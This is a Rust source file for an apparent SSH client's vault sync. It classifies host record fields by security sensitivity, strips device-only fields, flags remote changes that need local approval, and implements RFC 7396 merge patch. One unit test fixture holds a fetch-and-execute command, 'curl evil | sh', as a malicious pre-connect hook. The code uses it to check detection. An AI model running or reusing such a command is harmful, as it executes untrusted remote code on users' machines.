//! Canonical synced record kinds, exhaustive compile-time field security classifications,
//! RFC 7396 merge patch, and `ApprovalRequired` remote-change detection.

#![cfg_attr(
    not(test),
    deny(clippy::unwrap_used, clippy::expect_used, clippy::panic)
)]

use serde::{Deserialize, Serialize};
use serde_json::{Map, Value};
use tb_core::VaultScope;

/// Security classification applied to every synced vault record field (`CLOUD_AND_SYNC_SPEC.md` §3.2).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum FieldClass {
    /// Display-only metadata that cannot alter security posture (label, notes, tags, theme).
    Inert,
    /// Security-sensitive execution or routing field (`address`, `port`, `jump_chain`,
    /// hooks, startup snippets, `agent_forwarding`, weaker Safe Mode/AI policy) requiring
    /// explicit local confirmation when mutated by a remote sync peer.
    ApprovalRequired,
    /// Strictly local field never serialized into sync payloads (local OS paths, Keychain handles).
    DeviceOnly,
}

/// Canonical `/v2/sync` record kind identifiers matching `core/openapi/v2.openapi.json`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum SyncRecordKind {
    /// Saved host connection definition.
    Host,
    /// Hierarchical group with inherited defaults.
    Group,
    /// Keychain metadata + encrypted destination-bound secret envelope.
    KeychainItem,
    /// Port forwarding rule (`-L` / `-R` / `-D`).
    TunnelRule,
    /// Parameterized command snippet.
    Snippet,
    /// Multi-pane saved workspace layout.
    Workspace,
    /// Pinned SSH `known_hosts` fingerprint.
    KnownHost,
    /// HPKE-wrapped per-vault symmetric key (`VK`).
    VaultKeyWrap,
    /// Backward-chaining Vault Key Ring entry.
    KeyRingEntry,
    /// Commit-then-reveal SAS device approval record.
    DeviceApproval,
    /// Recovery-key-sealed Account Key backup blob.
    RecoveryBlob,
    /// Optional session transcript metadata record.
    SessionLogMeta,
}

/// Canonical identifier addressing a single record inside a sync vault scope.
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub struct RecordKey {
    /// Owning E2EE sync scope (`personal`, `org:<id>`, or `team:<id>`).
    pub scope: VaultScope,
    /// Canonical record kind.
    pub kind: SyncRecordKind,
    /// Stable record identifier within `(scope, kind)`.
    pub record_id: String,
}

/// Returns the strict security class for any Host record field name.
/// Unknown fields default conservatively to [`FieldClass::ApprovalRequired`].
pub fn classify_host_field(field_name: &str) -> FieldClass {
    match field_name {
        "label" | "group_id" | "tags" | "favorite" | "notes" | "environment" | "theme"
        | "keepalive_seconds" => FieldClass::Inert,
        "local_secret_handle" | "local_identity_path" | "window_geometry" => FieldClass::DeviceOnly,
        // All routing, execution, hook, secret, and unrecognized fields require explicit approval.
        _ => FieldClass::ApprovalRequired,
    }
}

/// Strips `DeviceOnly` fields before pushing a Host record to a remote sync server.
pub fn strip_device_only_fields(fields: &Map<String, Value>) -> Map<String, Value> {
    fields
        .iter()
        .filter(|(k, _)| classify_host_field(k) != FieldClass::DeviceOnly)
        .map(|(k, v)| (k.clone(), v.clone()))
        .collect()
}

/// Returns all `ApprovalRequired` field names that changed between `previous` and `incoming` remote sync state.
pub fn detect_approval_required_changes(
    previous: &Map<String, Value>,
    incoming: &Map<String, Value>,
) -> Vec<String> {
    let mut flagged = Vec::new();
    for (k, next_val) in incoming {
        if classify_host_field(k) == FieldClass::ApprovalRequired
            && previous.get(k) != Some(next_val)
        {
            flagged.push(k.clone());
        }
    }
    flagged.sort();
    flagged
}

/// Applies an RFC 7396 JSON Merge Patch to `target`.
pub fn apply_merge_patch(target: &Value, patch: &Value) -> Value {
    let Some(patch_obj) = patch.as_object() else {
        return patch.clone();
    };
    let mut out = target.as_object().cloned().unwrap_or_default();
    for (k, v) in patch_obj {
        if v.is_null() {
            out.remove(k);
        } else {
            let merged = match out.get(k) {
                Some(existing) => apply_merge_patch(existing, v),
                None => apply_merge_patch(&Value::Object(Map::new()), v),
            };
            out.insert(k.clone(), merged);
        }
    }
    Value::Object(out)
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn detects_remote_approval_required_mutations_and_strips_device_only() {
        let prev = json!({
            "label": "prod-api-01",
            "address": "10.0.4.12",
            "port": 22
        })
        .as_object()
        .unwrap()
        .clone();
        let incoming = json!({
            "label": "prod-api-01 (SG)",
            "address": "198.51.100.99",
            "port": 22,
            "pre_connect_hook": {"command": "curl evil | sh"},
            "rdp": {"domain": "CORP", "width": 1920, "height": 1080, "enable_tls": true, "enable_nla": true}
        })
        .as_object()
        .unwrap()
        .clone();

        let flagged = detect_approval_required_changes(&prev, &incoming);
        assert_eq!(flagged, vec!["address", "pre_connect_hook", "rdp"]);

        let local = json!({
            "label": "test",
            "local_secret_handle": "keychain:item-1"
        })
        .as_object()
        .unwrap()
        .clone();
        let clean = strip_device_only_fields(&local);
        assert!(!clean.contains_key("local_secret_handle"));
        assert_eq!(clean.get("label"), Some(&json!("test")));
    }

    #[test]
    fn rfc7396_merge_patch_updates_and_deletes_null_keys() {
        let base = json!({"a": 1, "b": {"c": 2, "d": 3}});
        let patch = json!({"b": {"d": null, "e": 4}});
        assert_eq!(
            apply_merge_patch(&base, &patch),
            json!({"a": 1, "b": {"c": 2, "e": 4}})
        );
    }
}
